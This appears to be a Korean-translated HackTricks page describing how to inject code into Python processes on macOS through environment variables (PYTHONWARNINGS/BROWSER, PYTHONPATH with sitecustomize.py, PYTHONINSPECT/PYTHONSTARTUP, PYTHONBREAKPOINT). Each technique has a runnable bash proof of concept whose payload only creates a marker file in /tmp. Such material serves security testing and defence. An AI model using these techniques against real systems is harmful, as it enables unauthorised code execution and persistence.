# <span class="translation-source-anchor" id="macos-python-application-injection"></span>macOS Python 애플리케이션 인젝션

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-the-pythonwarnings-and-browser-environment-variables"></span>`PYTHONWARNINGS` 및 `BROWSER` 환경 변수 이용

공격자가 Python 프로세스의 환경을 제어할 수 있다면, Python이 조작된 경고 옵션을 처리하는 동안 `antigravity` 모듈을 가져오게 하여 `PYTHONWARNINGS`와 `BROWSER`의 조합으로 명령을 실행할 수 있습니다. 이 기법은 `antigravity`가 Python의 `webbrowser` 모듈로 URL을 열고, 이 모듈이 `BROWSER` 환경 변수를 따르는 점을 이용합니다.<sup>[[1]](#references)</sup>

```bash
# Generate an example Python script.
echo "print('hi')" > /tmp/script.py

# Create /tmp/hacktricks through the inherited environment.
PYTHONWARNINGS="all:0:antigravity.x:0:0" BROWSER="/bin/sh -c 'touch /tmp/hacktricks' #%s" python3 /tmp/script.py

# With isolated mode, inject the warning rule using -W instead.
BROWSER="/bin/sh -c 'touch /tmp/hacktricks' #%s" python3 -I -W all:0:antigravity.x:0:0 /tmp/script.py
```

## <span class="translation-source-anchor" id="via-pythonpath-and-sitecustomizepy"></span>`PYTHONPATH` 및 `sitecustomize.py` 이용

정상적인 시작 과정에서 Python의 `site` 모듈은 사이트별 경로를 추가한 다음 `sitecustomize`라는 이름의 모듈을 가져오려고 시도합니다. 공격자는 공격자가 읽을 수 있는 디렉터리를 `PYTHONPATH`의 맨 앞에 배치하여 프로세스 환경을 제어하고, 대상 스크립트보다 먼저 Python이 페이로드를 가져오게 할 수 있습니다. `-S` 플래그는 자동 `site` 초기화를 비활성화하며, 격리 모드(`-I`)는 `PYTHONPATH`를 무시하고 `-s` 및 `-E`를 적용합니다.<sup>[[2]](#references)[[3]](#references)</sup>

```bash
mkdir -p /tmp/python-startup
cat >/tmp/python-startup/sitecustomize.py <<'EOF'
from pathlib import Path
Path('/tmp/python-sitecustomize-executed').touch()
EOF

PYTHONPATH=/tmp/python-startup python3 /tmp/script.py
```

상속된 `PYTHONPATH`가 아니라 쓰기 가능한 사용자 사이트를 통한 지속성은 [Python 시작 파일 `.pth`, `.start` 및 `usercustomize`](../../macos-auto-start-locations.md#python-startup-files-pth--usercustomize--sitecustomize)를 참조하세요.

## <span class="translation-source-anchor" id="via-pythoninspect-and-pythonstartup-after-a-script"></span>스크립트 실행 후 `PYTHONINSPECT` 및 `PYTHONSTARTUP` 이용

CPython 3.13 이상에서 `PYTHONINSPECT=1`로 실행한 스크립트는 종료되면 대화형 세션에 진입합니다. 표준 입력이 터미널이고 PyREPL을 사용할 수 있는 경우, 해당 세션은 대상 스크립트 **뒤에** , 프롬프트가 표시되기 전에 `PYTHONSTARTUP`에 지정된 파일을 실행합니다. 따라서 상속된 변수와 읽을 수 있는 시작 파일을 모두 제어하는 공격자는 스크립트를 수정하지 않고도 대상 프로세스에서 코드를 실행할 수 있습니다. 이는 스크립트 실행 후 발생하는 트리거이지, 일반적인 시작 후크가 아닙니다.<sup>[[3]](#references)[[5]](#references)[[6]](#references)</sup>

```bash
cat >/tmp/python-post.py <<'EOF'
from pathlib import Path
Path('/tmp/python-post-executed').touch()
EOF

# Run from a terminal using CPython 3.13+; exit the resulting prompt with Ctrl-D.
PYTHONINSPECT=1 PYTHONSTARTUP=/tmp/python-post.py python3.13 /tmp/script.py
```

이 방식은 이전 CPython 버전, 표준 입력이 터미널이 아닌 경우, 또는 `PYTHON_BASIC_REPL`이 기본 REPL을 강제하는 경우에는 시작 파일을 실행하지 않습니다. `-E`와 `-I`는 `PYTHON*` 변수를 무시합니다. 이 방식을 활용하기 전에 실제 인터프리터와 터미널 환경을 확인하세요.<sup>[[3]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="via-pythonbreakpoint"></span>`PYTHONBREAKPOINT` 이용

Python 3.7(PEP 553)부터 내장 함수 `breakpoint()`는 `sys.breakpointhook`이 가리키는 대상을 가져와 호출하며, 그 대상은 **`PYTHONBREAKPOINT`** 환경 변수(`package.module.callable`)에서 가져옵니다. 지정된 모듈을 가져오고 호출 가능한 대상을 실행하는 과정은 디버거가 일반적으로 나타나기 전에 이루어지므로, `breakpoint()`에 도달하는 프로세스의 환경을 제어하는 공격자는 (유지보수/디버깅 스크립트에서 흔히 발생하며, 때로는 프로덕션 경로에 그대로 남아 있기도 합니다) 코드 실행을 할 수 있습니다.<sup>[[4]](#references)</sup>

```bash
cat >/tmp/bp.py <<'EOF'
import sys
print("before")
breakpoint(*sys.argv[1:])
EOF

# breakpoint() invokes the chosen callable with its arguments
PYTHONBREAKPOINT="os.system" python3 /tmp/bp.py "touch /tmp/py-bp-executed"
ls -la /tmp/py-bp-executed
```

`PYTHONWARNINGS`/`PYTHONPATH`와 달리 이 방법은 대상이 실제로 `breakpoint()` 호출에 도달해야 하지만, 지정된 모듈의 **가져오기 부작용**만으로도 작동합니다(가져올 수 있는 모듈을 지정하면 됩니다. — 예를 들어 `PYTHONPATH`의 맨 앞에 배치한 모듈처럼 최상위 수준에서 코드를 실행하는 모듈을 지정하면 됩니다). `PYTHONBREAKPOINT=0`으로 설정하면 후크가 완전히 비활성화됩니다.



## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [환경 변수로 해킹하기 - elttam](https://www.elttam.com/blog/env/)
- [2] [site — 사이트별 구성 훅](https://docs.python.org/3/library/site.html)
- [3] [Python 명령줄 및 환경](https://docs.python.org/3/using/cmdline.html)
- [4] [PEP 553 — 내장 breakpoint() 및 PYTHONBREAKPOINT](https://peps.python.org/pep-0553/)
- [5] [CPython 인터프리터 REPL 디스패치(`Modules/main.c`)](https://github.com/python/cpython/blob/v3.15.2/Modules/main.c)
- [6] [CPython PyREPL 시작 파일 실행(`Lib/_pyrepl/main.py`)](https://github.com/python/cpython/blob/v3.15.2/Lib/_pyrepl/main.py)
{{#include ../../../banners/hacktricks-training.md}}
